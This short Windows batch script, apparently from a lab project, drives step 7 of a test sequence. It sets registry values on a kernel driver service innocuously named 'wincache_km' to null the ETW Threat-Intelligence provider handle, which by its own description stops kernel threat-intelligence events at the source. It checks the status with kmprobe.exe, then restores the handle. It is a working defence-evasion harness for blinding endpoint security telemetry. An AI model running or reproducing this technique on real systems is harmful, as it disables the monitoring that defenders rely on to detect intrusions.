@echo off
cd /d C:\UmbraLab\km
echo.
echo  [7] EtwTiOn: null the ETW-TI provider handle, kernel threat-int events stop at the source
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v DevOn /t REG_DWORD /d 1 /f >nul
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v EtwTiOn /t REG_DWORD /d 1 /f >nul
timeout /t 2 >nul
kmprobe.exe | findstr /i "KM_STATUS"
echo.
echo  EtwTiOn=0: handle restored to the original ETW_REG_ENTRY
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v EtwTiOn /t REG_DWORD /d 0 /f >nul
timeout /t 2 >nul
kmprobe.exe | findstr /i "KM_STATUS"
echo  done
